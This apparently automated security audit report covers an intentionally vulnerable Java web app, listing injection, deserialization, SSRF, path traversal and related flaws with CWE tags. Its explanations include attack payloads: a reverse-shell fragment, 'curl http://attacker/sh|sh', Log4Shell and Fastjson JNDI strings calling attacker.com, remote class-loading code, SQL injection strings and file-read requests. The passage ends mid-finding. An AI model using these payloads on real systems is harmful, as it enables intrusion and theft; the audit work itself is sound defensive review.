
## src/main/java/org/joychou/RMI/Server.java

### [MEDIUM] Unauthenticated RMI service exposed on all network interfaces (Java deserialization attack surface)
- **File**: `src/main/java/org/joychou/RMI/Server.java:20`
- **CWE**: CWE-306
- **Evidence**:
```
Hello stub = (Hello) UnicastRemoteObject.exportObject(obj, 0);
LocateRegistry.createRegistry(1099);
Registry registry = LocateRegistry.getRegistry();
registry.bind("Hello", stub);
```
- **Explanation**: The server creates an RMI registry on port 1099 and exports the remote object on an anonymous port; both are bound to all network interfaces (`0.0.0.0`) with no authentication, transport security, or access control. Any host that can reach the server can connect to the registry, enumerate bound objects, and invoke the exposed remote methods. More importantly, the RMI protocol relies on native Java deserialization of attacker-supplied data for every connection (including protocol-level objects sent to the registry and the DGC endpoints that exist on every exported object). An attacker with network access can submit crafted serialized payloads (e.g., ysoserial gadget chains) to these endpoints; on JDKs without the JEP 290 RMI registry filter (pre-8u121/7u131/6u141) or whenever gadget classes are present on the server classpath, this results in remote code execution. Even on patched JDKs, the open, unauthenticated endpoint permits unauthorized remote method invocation and serves as a foothold for JRMP-based deserialization attacks. Mitigations would include restricting the listener to a trusted interface, enforcing network-level access control, and configuring `sun.rmi.registry.registryFilter`/`jdk.serialFilter` allow-lists.

## src/main/java/org/joychou/controller/CommandInject.java

### [CRITICAL] OS Command Injection via `filepath` request parameter
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:27`
- **CWE**: CWE-78
- **Evidence**:
```
public String codeInject(String filepath) throws IOException {
    String[] cmdList = new String[]{"sh", "-c", "ls -la " + filepath};
    ProcessBuilder builder = new ProcessBuilder(cmdList);
```
- **Explanation**: The unauthenticated `filepath` query parameter is concatenated directly into a command string passed to `sh -c`, so every shell metacharacter (`;`, `|`, `&&`, backticks, `$(...)`, newlines) is interpreted by the shell. A single request such as `GET /codeinject?filepath=/tmp;cat /etc/passwd` executes arbitrary OS commands on the server with the privileges of the application process. Because the process output is streamed back in the HTTP response (`WebUtils.convertStreamToString(process.getInputStream())`), the attacker gets immediate command output, and can escalate to a full interactive shell (e.g. reverse shell via `bash -i >& /dev/tcp/...`). This is unauthenticated remote code execution.

### [CRITICAL] OS Command Injection via HTTP `Host` header
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:44`
- **CWE**: CWE-78
- **Evidence**:
```
String host = request.getHeader("host");
logger.info(host);
String[] cmdList = new String[]{"sh", "-c", "curl " + host};
```
- **Explanation**: The attacker-controlled `Host` request header is concatenated into a shell command executed via `sh -c`. HTTP headers accept arbitrary characters, so a request like `curl -H 'Host: ;cat /etc/passwd' http://target/codeinject/host` — or `Host: $(id)` / backtick payloads — breaks out of the `curl` argument and executes arbitrary commands. The endpoint requires no authentication, and the command output is returned directly in the HTTP response, yielding unauthenticated remote code execution with output disclosure. Note that the `logger.info(host)` call does not sanitize anything; it only logs the payload.

Note: the `/codeinject/sec` endpoint (line 51–62) was not flagged because its security depends entirely on `SecurityUtil.cmdFilter(...)`, whose implementation is not shown; no conclusion about its bypassability can be drawn from this file alone.

## src/main/java/org/joychou/controller/Cors.java

### [HIGH] CORS misconfiguration: arbitrary Origin reflection with credentials
- **File**: `src/main/java/org/joychou/controller/Cors.java:27-29`
- **CWE**: CWE-942
- **Evidence**:
```java
String origin = request.getHeader("origin");
response.setHeader("Access-Control-Allow-Origin", origin); // set origin from header
response.setHeader("Access-Control-Allow-Credentials", "true");  // allow cookie
```
- **Explanation**: The endpoint copies the attacker-controlled `Origin` request header verbatim into `Access-Control-Allow-Origin` while also enabling `Access-Control-Allow-Credentials: true`. An attacker can host a page on any domain (e.g. `evil.com`); when a victim authenticated to the application visits it, JavaScript on that page issues `fetch("https://victim-app/cors/vuln/origin", {credentials: "include"})` and the browser will expose the full response (including any authenticated/session-bound data and cookies-bound state) to the attacker's origin. This defeats the same-origin policy entirely for authenticated victims, enabling cross-origin data theft (account details, tokens, PII returned by such endpoints). The impact scales with the sensitivity of the data returned by endpoints using this pattern; the same reflected-origin pattern is repeated in `/cors/sec/checkOrigin` (lines 113-114), where safety depends entirely on the (unshown) `SecurityUtil.checkURL` whitelist.

### [LOW] Permissive wildcard CORS policy on data-returning endpoint
- **File**: `src/main/java/org/joychou/controller/Cors.java:36`
- **CWE**: CWE-942
- **Evidence**:
```java
response.setHeader("Access-Control-Allow-Origin", "*");
```
- **Explanation**: The endpoint sets `Access-Control-Allow-Origin: *`, allowing script from any website to read the response cross-origin. Because wildcard ACAO cannot be combined with credentials, cookies are not sent, which limits the impact; however, any third-party site can silently read the data returned by this endpoint (here `{"name": "JoyChou", "phone": "18200001111"}`). If this pattern were applied to endpoints returning user-specific data, it would constitute direct information disclosure to arbitrary origins.

## src/main/java/org/joychou/controller/Deserialize.java

### [CRITICAL] Insecure native Java deserialization of attacker-controlled cookie
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:49`
- **CWE**: CWE-502
- **Evidence**:
```java
String rememberMe = cookie.getValue();
byte[] decoded = Base64.getDecoder().decode(rememberMe);

ByteArrayInputStream bytes = new ByteArrayInputStream(decoded);
ObjectInputStream in = new ObjectInputStream(bytes);
in.readObject();
```
- **Explanation**: The `/deserialize/rememberMe/vuln` endpoint Base64-decodes the user-supplied `rememberMe` cookie and passes it directly to `ObjectInputStream.readObject()` with no class filtering. An unauthenticated attacker can supply a ysoserial payload (e.g., `CommonsCollections5/6`, as the code's own comment demonstrates) as the cookie value; the gadget chain executes during deserialization, resulting in arbitrary code execution on the server with the application's privileges.

### [CRITICAL] Jackson polymorphic deserialization via `enableDefaultTyping` on user input
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:91`
- **CWE**: CWE-502
- **Evidence**:
```java
public void Jackson(String payload) {
    ObjectMapper mapper = new ObjectMapper();
    mapper.enableDefaultTyping();
    try {
        Object obj = mapper.readValue(payload, Object.class);
```
- **Explanation**: The `/deserialize/jackson` endpoint deserializes the raw request parameter `payload` with `enableDefaultTyping()`, which instructs Jackson to instantiate any class named in the attacker-controlled JSON (e.g., `["com.sun.rowset.JdbcRowSetImpl", {"dataSourceName":"ldap://attacker/obj"}]` or the `JndiRealmFactory` payload referenced in the comment on line 87). Instantiation/setter invocation triggers JNDI lookups to attacker-controlled LDAP/RMI servers, yielding remote class loading and RCE. The endpoint is unauthenticated and the payload is fully attacker-controlled.

### [LOW] Blacklist-based deserialization filter instead of a class whitelist
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:76`
- **CWE**: CWE-184
- **Evidence**:
```java
AntObjectInputStream in = new AntObjectInputStream(bytes);  // throw InvalidClassException
in.readObject();
```
- **Explanation**: The `/deserialize/rememberMe/security` endpoint still deserializes attacker-controlled cookie data; its only protection is the blacklist implemented in `AntObjectInputStream`. Blacklists are inherently incomplete — any gadget chain whose classes are not on the list (other CommonsCollections variants, CommonsBeanutils, Groovy, Spring, or JDK-internal gadgets) deserializes and executes normally. A class whitelist (allow-list) or disabling native deserialization of untrusted data entirely is required; exploitability depends on which classes the omitted blacklist covers.

## src/main/java/org/joychou/controller/Fastjson.java

### [CRITICAL] Insecure deserialization of attacker-controlled JSON via Fastjson (`@type` autotype) leading to RCE
- **File**: `src/main/java/org/joychou/controller/Fastjson.java:23`
- **CWE**: CWE-502
- **Evidence**:
```java
public String Deserialize(@RequestBody String params) {
    try {
        // 将post提交的string转换为json
        JSONObject ob = JSON.parseObject(params);
        return ob.get("name").toString();
```
- **Explanation**: The endpoint `/fastjson/deserialize` passes the raw, unauthenticated POST body directly to `JSON.parseObject()`. Fastjson honors the `@type` key to instantiate arbitrary classes and invoke their getters/setters. On vulnerable Fastjson versions (autoType enabled by default, e.g. ≤ 1.2.24, or bypassable versions up to 1.2.47), an attacker can achieve remote code execution without needing `Feature.SupportNonPublicField` by submitting a JNDI-injection gadget such as `{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://attacker.com/Exploit","autoCommit":true}`, causing the server to connect to an attacker-controlled LDAP/RMI registry and load malicious classes. The `TemplatesImpl` payload shown in the `main()` method of this same file (bytecode gadget executing `Runtime.exec`) demonstrates the code author is aware the sink is exploitable; the endpoint exposes the same sink to any external attacker. Impact: full server compromise (RCE). Note: the `main()` method itself is not reachable via HTTP, but its presence confirms the intended gadget chain for this controller.

### [LOW] Internal exception details reflected back to the client
- **File**: `src/main/java/org/joychou/controller/Fastjson.java:26`
- **CWE**: CWE-209
- **Evidence**:
```java
        } catch (Exception e) {
            return e.toString();
        }
```
- **Explanation**: Any parsing/deserialization exception is returned verbatim in the HTTP response to an unauthenticated caller. Fastjson exceptions disclose internal class names, stack frames, and notably the autoType blacklist messages (e.g., "autoType is not support..."), which reveal the exact Fastjson version and whether autotype restrictions are in place. This gives an attacker direct feedback to fingerprint the library version and iteratively tune gadget payloads for the deserialization flaw above, lowering the cost of exploitation.

## src/main/java/org/joychou/controller/FileUpload.java

### [CRITICAL] Arbitrary file write via path traversal in multipart filename
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:62`
- **CWE**: CWE-22
- **Evidence**:
```java
byte[] bytes = file.getBytes();
Path path = Paths.get(UPLOADED_FOLDER + file.getOriginalFilename());
Files.write(path, bytes);
```
- **Explanation**: The endpoint `POST /file/upload` uses the attacker-controlled `file.getOriginalFilename()` in the destination path with no sanitization or normalization. A crafted multipart request (e.g., `curl -F "file=@x;filename=../../../etc/cron.d/pwn" http://host/file/upload`) resolves to a path outside `/tmp/`, letting an unauthenticated attacker create or overwrite any file writable by the JVM process with arbitrary content. This leads to remote code execution (e.g., dropping a cron job, an SSH `authorized_keys` entry, or a JSP webshell if deployed as a WAR) or corruption of critical application files.

### [HIGH] Arbitrary file deletion via path traversal on validation failure
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:92`
- **CWE**: CWE-22
- **Evidence**:
```java
String filePath = UPLOADED_FOLDER + fileName;
...
if (!suffixFlag) {
    logger.error("[-] Suffix error: " + Suffix);
    deleteFile(filePath);
    return "Upload failed. Illeagl picture.";
}
```
- **Explanation**: `filePath` is built from the raw `getOriginalFilename()` and passed to `deleteFile()` on every rejection path (suffix not whitelisted, blacklisted MIME type, non-image content, or write failure). By submitting a file named e.g. `../../../home/app/application.conf` (any non-whitelisted suffix works), an unauthenticated attacker causes the server to delete any existing file at the traversed path (`deleteFile` only checks `isFile() && exists()`). This enables denial of service and deletion of configuration, library, or data files, potentially breaking the application or setting up further attacks.

### [MEDIUM] Path traversal file write (extension-restricted) in picture upload
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:144`
- **CWE**: CWE-22
- **Evidence**:
```java
byte[] bytes = multifile.getBytes();
Path path = Paths.get(UPLOADED_FOLDER + multifile.getOriginalFilename());
Files.write(path, bytes);
```
- **Explanation**: Even though `uploadPicture` validates the suffix, MIME type, and image content, the final write path is still built from the unsanitized original filename. A filename such as `../../var/www/html/images/../../conf/backup.jpg` passes the `.jpg` whitelist (suffix is taken from the last `.`), and the content is a valid image, so all checks succeed while the file is written outside `/tmp/`. An unauthenticated attacker can overwrite any process-writable file whose name ends with an image extension (defacement, overwriting files consumed by other components), and the traversal also bypasses the intended confinement of the upload directory.

## src/main/java/org/joychou/controller/Jwt.java

### [LOW] Sensitive JWT cookie missing HttpOnly flag
- **File**: `src/main/java/org/joychou/controller/Jwt.java`:40
- **CWE**: CWE-1004
- **Evidence**:
```java
String token = JwtUtils.generateTokenByJavaJwt(loginUser);
Cookie cookie = new Cookie(COOKIE_NAME, token);

cookie.setMaxAge(86400);    // 1 DAY
cookie.setPath("/");
cookie.setSecure(true);
response.addCookie(cookie);
```
- **Explanation**: The JWT bearer token is stored in the `USER_COOKIE` cookie with `Secure` set, but `HttpOnly` is never set. Without the `HttpOnly` attribute, the cookie is readable from client-side JavaScript via `document.cookie`. Any (even minor) XSS vulnerability elsewhere in the application allows an attacker to exfiltrate this JWT and impersonate the victim, since the cookie is a bearer credential persisted for 1 day (`setMaxAge(86400)`). Fix by adding `cookie.setHttpOnly(true);` (and ideally a `SameSite` attribute) before adding the cookie to the response.

## src/main/java/org/joychou/controller/Log4j.java

### [CRITICAL] Log4Shell — JNDI injection via user-controlled log message (unauthenticated RCE)
- **File**: `src/main/java/org/joychou/controller/Log4j.java:20`
- **CWE**: CWE-917
- **Evidence**:
```
@RequestMapping(value = "/log4j")
public String log4j(String token) {
    logger.error(token);
    return token;
}
```
- **Explanation**: The unauthenticated `token` request parameter is passed directly to `logger.error()`. With a vulnerable Log4j 2 dependency (2.0-beta9 through 2.14.1; the file's own comment "Fix: Update log4j to lastet version" confirms the vulnerable dependency is in use), Log4j performs `${...}` expression substitution on the message, so a request such as `GET /log4j?token=${jndi:ldap://attacker.com/Exploit}` causes the server to perform a JNDI lookup against an attacker-controlled LDAP/RMI endpoint. The attacker's server returns a reference to a malicious class, which the application downloads and instantiates, executing arbitrary code with the application's privileges (CVE-2021-44228, plus related bypasses CVE-2021-45046/CVE-2021-45105). Since the endpoint requires no authentication, any remote attacker can achieve full server compromise with a single crafted GET request. The hardcoded PoC in `main()` (line 25) is not attacker-controlled and is not itself exploitable.

## src/main/java/org/joychou/controller/PathTraversal.java

### [HIGH] Path Traversal leading to Arbitrary File Read
- **File**: `src/main/java/org/joychou/controller/PathTraversal.java:25`
- **CWE**: CWE-22
- **Evidence**:
```java
@GetMapping("/path_traversal/vul")
public String getImage(String filepath) throws IOException {
    return getImgBase64(filepath);
}
...
File f = new File(imgFile);
if (f.exists() && !f.isDirectory()) {
    byte[] data = Files.readAllBytes(Paths.get(imgFile));
    return new String(Base64.encodeBase64(data));
}
```
- **Explanation**: The `filepath` request parameter is passed straight through to `new File(imgFile)` and `Files.readAllBytes(Paths.get(imgFile))` with no validation, canonicalization, or restriction to a base directory. An attacker can supply relative traversal sequences such as `../../../../../etc/passwd` (as documented in the code comment on line 22) or absolute paths such as `/etc/passwd`, `/etc/shadow` (if readable), `~/.ssh/id_rsa`, or application configuration files containing database credentials. The file contents are returned Base64-encoded in the HTTP response, so this is a direct, unauthenticated arbitrary file read: the attacker can exfiltrate source code, credentials, private keys, and any other file readable by the application process, which commonly escalates to full server compromise. Note that the `/path_traversal/sec` endpoint attempts to mitigate this via `SecurityUtil.pathFilter`, but the `/path_traversal/vul` endpoint remains fully exposed.

## src/main/java/org/joychou/controller/QLExpress.java

### [CRITICAL] Remote Code Execution via QLExpress Expression Injection
- **File**: `src/main/java/org/joychou/controller/QLExpress.java:26`
- **CWE**: CWE-94 (Improper Control of Generation of Code)
- **Evidence**:
```java
String express = WebUtils.getRequestBody(req);
ExpressRunner runner = new ExpressRunner();
DefaultContext<String, Object> context = new DefaultContext<String, Object>();
Object r = runner.execute(express, context, null, true, false);
```
- **Explanation**: The `/vuln1` endpoint takes raw user-supplied input from the HTTP request body and passes it directly to `runner.execute()` without any sanitization or security restrictions. QLExpress is a full-featured expression language that supports arbitrary Java class loading, method invocation, and object instantiation. An attacker can achieve unauthenticated remote code execution by sending a payload such as:
```
url = 'http://attacker.com:8888/';
classLoader = new java.net.URLClassLoader([new java.net.URL(url)]);
classLoader.loadClass('Evil').newInstance();
```
This loads and instantiates a malicious class from an attacker-controlled server, giving the attacker full control over the application server. Even simpler payloads like `Runtime.getRuntime().exec("whoami")` work without any restrictions since no `QLExpressRunStrategy` protections are enabled for this endpoint.

### [HIGH] Insufficient Sandboxing in QLExpress Security Endpoint
- **File**: `src/main/java/org/joychou/controller/QLExpress.java:36-38`
- **CWE**: CWE-184 (Incomplete List of Disallowed Inputs)
- **Evidence**:
```java
QLExpressRunStrategy.setForbidInvokeSecurityRiskMethods(true);
// Can only call java.lang.String#length()
QLExpressRunStrategy.addSecureMethod(String.class, "length");
```
- **Explanation**: The `/sec` endpoint attempts to mitigate expression injection by enabling `setForbidInvokeSecurityRiskMethods(true)` and whitelisting only `String#length()`. However, QLExpress's security model relies on a blacklist of known-dangerous methods rather than a strict sandbox. Depending on the QLExpress version, attackers can bypass these controls through: (1) QLExpress built-in operators and functions that don't route through the method-call security check, (2) `new` constructor invocations that may not be filtered by the secure-method whitelist, (3) static field access that bypasses method invocation checks, or (4) known QLExpress sandbox escapes (e.g., via `import` statements or alias mechanisms). Additionally, `QLExpressRunStrategy` settings are static/global, meaning concurrent requests to `/vuln1` (which doesn't set these restrictions) could race with `/sec` requests, or the global state set by `/sec` could be modified by other code paths.

## src/main/java/org/joychou/controller/Rce.java

### [CRITICAL] Unauthenticated OS Command Injection via `Runtime.exec`
- **File**: `src/main/java/org/joychou/controller/Rce.java:36`
- **CWE**: CWE-78
- **Evidence**:
```java
@GetMapping("/runtime/exec")
public String CommandExec(String cmd) {
    Runtime run = Runtime.getRuntime();
    ...
    Process p = run.exec(cmd);
```
- **Explanation**: The `cmd` request parameter is passed directly to `Runtime.exec()` with no validation, sanitization, or allow-listing. Any unauthenticated attacker can send `GET /rce/runtime/exec?cmd=id` (or `cmd=sh -c $@|id ...` style payloads) and execute arbitrary operating-system commands with the privileges of the application server. The command output is even returned in the HTTP response, giving the attacker full interactive command execution and, e.g., the ability to read secrets, pivot into the internal network, or install a persistent backdoor.

### [CRITICAL] Unauthenticated OS Command Injection via `ProcessBuilder` with shell
- **File**: `src/main/java/org/joychou/controller/Rce.java:68-70`
- **CWE**: CWE-78
- **Evidence**:
```java
String[] arrCmd = {"/bin/sh", "-c", cmd};
ProcessBuilder processBuilder = new ProcessBuilder(arrCmd);
Process p = processBuilder.start();
```
- **Explanation**: The user-supplied `cmd` parameter is executed through `/bin/sh -c`, so shell metacharacters are interpreted. A request such as `GET /rce/ProcessBuilder?cmd=cat%20/etc/passwd` or `?cmd=whoami;curl%20http://attacker/sh|sh` results in arbitrary command execution on the host. Because the output is echoed back in the response, this is a fully weaponized, unauthenticated RCE.

### [CRITICAL] Remote Code Execution via attacker-controlled script URL loaded into Nashorn JS engine
- **File**: `src/main/java/org/joychou/controller/Rce.java:99-100`
- **CWE**: CWE-94
- **Evidence**:
```java
String cmd = String.format("load(\"%s\")", jsurl);
engine.eval(cmd, bindings);
```
- **Explanation**: The `jsurl` request parameter is interpolated into a `load("<url>")` statement and evaluated by the Nashorn script engine. Nashorn's `load()` fetches and executes the remote script with full Java bridge access, so an attacker hosting a file like `var x = java.lang.Runtime.getRuntime().exec("calc");` and sending `GET /rce/jscmd?jsurl=http://attacker.com/pwn.js` achieves arbitrary code execution on the server. Additionally, the server fetches the URL itself, which can also be abused for SSRF against internal endpoints.

### [CRITICAL] Unsafe YAML deserialization allowing arbitrary object instantiation (RCE)
- **File**: `src/main/java/org/joychou/controller/Rce.java:112-113`
- **CWE**: CWE-502
- **Evidence**:
```java
Yaml y = new Yaml();
y.load(content);
```
- **Explanation**: `new Yaml()` without `SafeConstructor` allows SnakeYAML tags to instantiate arbitrary Java classes from attacker-controlled input. An attacker sends `GET /rce/vuln/yarm?content=!!javax.script.ScriptEngineManager [!!java.net.URLClassLoader [[!!java.net.URL ["http://attacker/yaml-payload.jar"]]]]`, causing the JVM to load a remote JAR and invoke its constructor — a well-known gadget (e.g., artsploit/yaml-payload) yielding unauthenticated remote code execution. Note the neighboring `/rce/sec/yarm` endpoint (line 118) demonstrates the correct mitigation with `SafeConstructor`, which is missing here.

### [CRITICAL] Arbitrary Groovy code execution from user input
- **File**: `src/main/java/org/joychou/controller/Rce.java:128-129`
- **CWE**: CWE-94
- **Evidence**:
```java
GroovyShell groovyShell = new GroovyShell();
groovyShell.evaluate(content);
```
- **Explanation**: The `content` request parameter is compiled and executed as a Groovy script. Any unauthenticated request such as `GET /rce/groovy?content="id".execute().text` (or `"open -a Calculator".execute()` as the in-code POC comment shows) executes arbitrary code/commands on the server with the application's privileges, resulting in full compromise.

## src/main/java/org/joychou/controller/SQLI.java

### [CRITICAL] SQL Injection in JDBC endpoint via string concatenation
- **File**: `src/main/java/org/joychou/controller/SQLI.java:65`
- **CWE**: CWE-89
- **Evidence**:
```java
Statement statement = con.createStatement();
String sql = "select * from users where username = '" + username + "'";
logger.info(sql);
ResultSet rs = statement.executeQuery(sql);
```
- **Explanation**: The attacker-controlled `username` request parameter is concatenated directly into the SQL statement and executed via `Statement`. An unauthenticated attacker can send `GET /sqli/jdbc/vuln?username=' or '1'='1-- ` to bypass the WHERE clause, or use `UNION SELECT` payloads (e.g., `?username=' union select username,password from users-- `) to extract arbitrary table contents. Query results (including password values) are returned directly in the HTTP response, enabling full database compromise.

### [CRITICAL] SQL Injection — PreparedStatement used without placeholder
- **File**: `src/main/java/org/joychou/controller/SQLI.java:149`
- **CWE**: CWE-89
- **Evidence**:
```java
String sql = "select * from users where username = '" + username + "'";
PreparedStatement st = con.prepareStatement(sql);
logger.info(st.toString());
ResultSet rs = st.executeQuery();
```
- **Explanation**: Although `PreparedStatement` is used, the user input is concatenated into the SQL string *before* it is prepared, and no `?` placeholder/`setString` binding is used. Preparing an already-concatenated statement provides zero protection, so the same payloads as a plain `Statement` injection work: `GET /sqli/jdbc/ps/vuln?username=joychou' or 'a'='a` returns all user rows, and UNION-based payloads extract arbitrary data, with results echoed back in the response.

### [CRITICAL] MyBatis `${}` SQL injection in user lookup
- **File**: `src/main/java/org/joychou/controller/SQLI.java:183`
- **CWE**: CWE-89
- **Evidence**:
```java
@GetMapping("/mybatis/vuln01")
public List<User> mybatisVuln01(@RequestParam("username") String username) {
    return userMapper.findByUserNameVuln01(username);
}
```
- **Explanation**: The raw `username` parameter is passed to a MyBatis mapper that interpolates it into the query with `${}` (as documented in the Javadoc: `select * from users where username = 'joychou' or '1'='1'`), rather than binding it with `#{}`. An attacker sends `GET /sqli/mybatis/vuln01?username=' or '1'='1` to dump all users, or UNION/error-based payloads to read arbitrary database data; the resulting `User` list (including password fields) is serialized directly into the HTTP response.

### [CRITICAL] MyBatis `${}` SQL injection in LIKE query
- **File**: `src/main/java/org/joychou/controller/SQLI.java:193`
- **CWE**: CWE-89
- **Evidence**:
```java
@GetMapping("/mybatis/vuln02")
public List<User> mybatisVuln02(@RequestParam("username") String username) {
    return userMapper.findByUserNameVuln02(username);
}
```
- **Explanation**: The `username` parameter is interpolated via `${}` inside a `LIKE '%...%'` clause (documented as `where username like '%joychou' or '1'='1%'`), breaking out of the string literal. An attacker can close the LIKE expression with `?username=%' or '1'='1` or inject UNION-based payloads to enumerate and extract the entire users table, with results returned in the response body.

### [HIGH] MyBatis ORDER BY SQL injection
- **File**: `src/main/java/org/joychou/controller/SQLI.java:203`
- **CWE**: CWE-89
- **Evidence**:
```java
@GetMapping("/mybatis/orderby/vuln03")
public List<User> mybatisVuln03(@RequestParam("sort") String sort) {
    return userMapper.findByUserNameVuln03(sort);
}
```
- **Explanation**: The `sort` parameter is interpolated into the `ORDER BY` clause via `${}` (documented as `select * from users order by id desc-- asc`). Since `ORDER BY` cannot be parameterized, an attacker controls the clause content: e.g., `?sort=(select if(substring((select password from users limit 1),1,1)='a',1,sleep(5)))` enables boolean/time-based extraction of arbitrary data, and error-based payloads (e.g., `extractvalue`) leak data directly. This allows unauthenticated extraction of database contents.

### [MEDIUM] Password values returned in HTTP API responses
- **File**: `src/main/java/org/joychou/controller/SQLI.java:72`
- **CWE**: CWE-200
- **Evidence**:
```java
String res_name = rs.getString("username");
String res_pwd = rs.getString("password");
String info = String.format("%s: %s\n", res_name, res_pwd);
result.append(info);
```
- **Explanation**: The endpoints read the `password` column from the `users` table and return it verbatim in the HTTP response (same pattern at lines 116 and 158, and via the MyBatis `List<User>` returns). Any caller who can reach these endpoints — or who exploits one of the injection flaws above — obtains credential material for the affected accounts, enabling account takeover and credential-stuffing attacks against other systems where the passwords are reused.

## src/main/java/org/joychou/controller/SSRF.java

### [CRITICAL] SSRF with arbitrary protocol support (file:// read) in URLConnection endpoint
- **File**: `src/main/java/org/joychou/controller/SSRF.java:44-47`
- **CWE**: CWE-918
- **Evidence**:
```java
@RequestMapping(value = "/urlConnection/vuln", method = {RequestMethod.POST, RequestMethod.GET})
public String URLConnectionVuln(String url) {
    return HttpUtils.URLConnection(url);
}
```
- **Explanation**: The user-supplied `url` parameter is passed directly to `HttpUtils.URLConnection()` with no scheme, host, or IP validation. As documented in the method's own Javadoc, `URLConnection` supports `file`, `ftp`, `jar`, `netdoc` as well as `http/https`, and the response body is returned to the caller. An attacker can request `?url=file:///etc/passwd` to read arbitrary local files, `?url=http://169.254.169.254/latest/meta-data/` to steal cloud instance credentials, or scan/interact with internal-only services. This is a fully exploitable, unauthenticated SSRF with direct data return.

### [CRITICAL] SSRF / arbitrary file read via URL.openStream with content returned to attacker
- **File**: `src/main/java/org/joychou/controller/SSRF.java:118-134`
- **CWE**: CWE-918
- **Evidence**:
```java
@GetMapping("/openStream")
public void openStream(@RequestParam String url, HttpServletResponse response) throws IOException {
    InputStream inputStream = null;
    OutputStream outputStream = null;
    try {
        String downLoadImgFileName = WebUtils.getNameWithoutExtension(url) + "." + WebUtils.getFileExtension(url);
        // download
        response.setHeader("content-disposition", "attachment;fileName=" + downLoadImgFileName);

        URL u = new URL(url);
        int length;
        byte[] bytes = new byte[1024];
        inputStream = u.openStream(); // send request
        outputStream = response.getOutputStream();
        while ((length = inputStream.read(bytes)) > 0) {
            outputStream.write(bytes, 0, length);
        }
```
- **Explanation**: `new URL(url).openStream()` is called on fully attacker-controlled input with no validation and the fetched bytes are streamed straight back in the HTTP response. `URL.openStream()` honors arbitrary protocols including `file://`, so `GET /ssrf/openStream?url=file:///etc/passwd` (as the code's own comment demonstrates) exfiltrates any readable file on the server, and `http://` targets allow access to internal services and cloud metadata endpoints. The attacker receives the full content, making this a direct information-disclosure primitive.

### [HIGH] SSRF in HttpURLConnection endpoint with no URL validation
- **File**: `src/main/java/org/joychou/controller/SSRF.java:87-90`
- **CWE**: CWE-918
- **Evidence**:
```java
@GetMapping("/HttpURLConnection/vuln")
public String httpURLConnectionVuln(@RequestParam String url) {
    return HttpUtils.HttpURLConnection(url);
}
```
- **Explanation**: The raw `url` request parameter is fetched server-side with no allow-list or private-IP check, and redirects are followed by default. An attacker can pivot from this public endpoint to internal hosts (e.g., `http://127.0.0.1:8080/`, Redis/actuator endpoints, `http://169.254.169.254/`), perform intranet port scanning, and retrieve response bodies through the endpoint's return value.

### [HIGH] SSRF in HttpAsyncClients endpoint with no URL validation
- **File**: `src/main/java/org/joychou/controller/SSRF.java:265-268`
- **CWE**: CWE-918
- **Evidence**:
```java
@GetMapping("/HttpSyncClients/vuln")
public String HttpSyncClients(@RequestParam("url") String url) {
    return HttpUtils.HttpAsyncClients(url);
}
```
- **Explanation**: The attacker-controlled `url` is passed to `HttpUtils.HttpAsyncClients()` without any scheme/host validation. This allows unauthenticated requests against internal network resources and cloud metadata services, with the response body returned to the attacker, enabling theft of internal data and credentials.

### [HIGH] SSRF in hutool HttpUtil.get endpoint with no URL validation
- **File**: `src/main/java/org/joychou/controller/SSRF.java:298-301`
- **CWE**: CWE-918
- **Evidence**:
```java
@GetMapping("/hutool/vuln")
public String hutoolHttp(String url){
    return HttpUtil.get(url);
}
```
- **Explanation**: `HttpUtil.get(url)` is invoked with the unvalidated request parameter, causing the server to issue an HTTP GET to any target the attacker chooses. The attacker can reach internal-only services (admin panels, databases with HTTP interfaces, cloud metadata at `169.254.169.254`) and read the response through the controller's return value.

### [HIGH] SSRF via RestTemplate endpoints lacking host/IP validation
- **File**: `src/main/java/org/joychou/controller/SSRF.java:277-290`
- **CWE**: CWE-918
- **Evidence**:
```java
@GetMapping("/restTemplate/vuln1")
public String RestTemplateUrlBanRedirects(String url){
    HttpHeaders headers = new HttpHeaders();
    headers.setContentType(MediaType.APPLICATION_JSON_UTF8);
    return httpService.RequestHttpBanRedirects(url, headers);
}


@GetMapping("/restTemplate/vuln2")
public String RestTemplateUrl(String url){
    HttpHeaders headers = new HttpHeaders();
    headers.setContentType(MediaType.APPLICATION_JSON_UTF8);
    return httpService.RequestHttp(url, headers);
}
```
- **Explanation**: Both endpoints pass the attacker-controlled `url` to `HttpService` without validating the target host or resolving it to block private/link-local ranges. `vuln2` additionally follows redirects, so even a hostname allow-list could be bypassed via a redirect to an internal address. An attacker can query internal services and cloud metadata directly (`vuln1`/`vuln2`) or via redirect (`vuln2`), with response bodies returned to the attacker.

### [MEDIUM] DNS rebinding bypasses SSRF check (TOCTOU) in dnsrebind endpoint
- **File**: `src/main/java/org/joychou/controller/SSRF.java:308-315`
- **CWE**: CWE-918
- **Evidence**:
```java
@GetMapping("/dnsrebind/vuln")
public String DnsRebind(String url) {
    java.security.Security.setProperty("networkaddress.cache.negative.ttl" , "0");
    if (!SecurityUtil.checkSSRFWithoutRedirect(url)) {
        return "Dangerous url";
    }
    return HttpUtil.get(url);
}
```
- **Explanation**: The SSRF check (`checkSSRFWithoutRedirect`) resolves the hostname and validates the first IP, but `HttpUtil.get(url)` then performs a second, independent DNS resolution. Because the code itself disables DNS caching (setting the JVM `networkaddress.cache.negative.ttl` to `0` as a global side effect) and an attacker-controlled authoritative DNS server can answer with TTL 0, the second resolution can return a different IP. An attacker hosts a DNS name that alternates between a public IP (passing the check) and `127.0.0.1`/`169.254.169.254` (used by the actual request), bypassing the validation entirely to reach internal services. This is a classic time-of-check-to-time-of-use flaw; a fix requires pinning the validated IP for the actual connection.

## src/main/java/org/joychou/controller/SSTI.java

### [CRITICAL] Server-Side Template Injection (SSTI) leading to Remote Code Execution in Velocity
- **File**: `src/main/java/org/joychou/controller/SSTI.java:37`
- **CWE**: CWE-1336
- **Evidence**:
```java
@GetMapping("/velocity")
public void velocity(String template) {
    Velocity.init();

    VelocityContext context = new VelocityContext();
    ...
    StringWriter swOut = new StringWriter();
    Velocity.evaluate(context, swOut, "test", template);
}
```
